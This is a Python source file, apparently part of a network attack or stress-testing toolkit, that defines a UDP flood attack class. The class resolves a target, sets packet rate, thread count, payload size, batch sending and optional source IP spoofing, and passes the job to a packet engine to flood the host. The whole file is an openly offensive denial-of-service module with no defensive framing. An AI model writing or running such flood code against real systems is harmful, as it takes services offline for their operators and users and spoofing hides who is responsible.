from typing import Any

import structlog

from attack.base import BaseAttacker
from engines.packet import make_job, resolve_ipv4, run_job
from engines.packet.runner import split_target

logger = structlog.get_logger(__name__)


class UDPFloodAttack(BaseAttacker):
    name = "udp_flood"
    description = "UDP flood with pre-built payloads and sendmmsg batches"

    async def run(
        self,
        target: str = "",
        port: int = 0,
        rate: int = 1000,
        packet_size: int = 512,
        threads: int = 10,
        spoof: bool = False,
        source_ip: str | None = None,
        batch: int = 0,
        pool_size: int = 16384,
        max_packets: int = 0,
        max_requests: int = 0,
        duration: float = 0.0,
        **kwargs: Any,
    ) -> None:
        host, resolved_port = split_target(target, 53)
        job = make_job(
            vector="udp",
            target_ip=resolve_ipv4(host),
            port=port or resolved_port,
            rate=rate,
            workers=threads,
            batch=batch,
            spoof=spoof,
            source_ip=source_ip,
            payload_size=packet_size,
            pool_size=pool_size,
            max_packets=max_packets or max_requests,
            duration=duration,
        )
        await run_job(self.session, job)
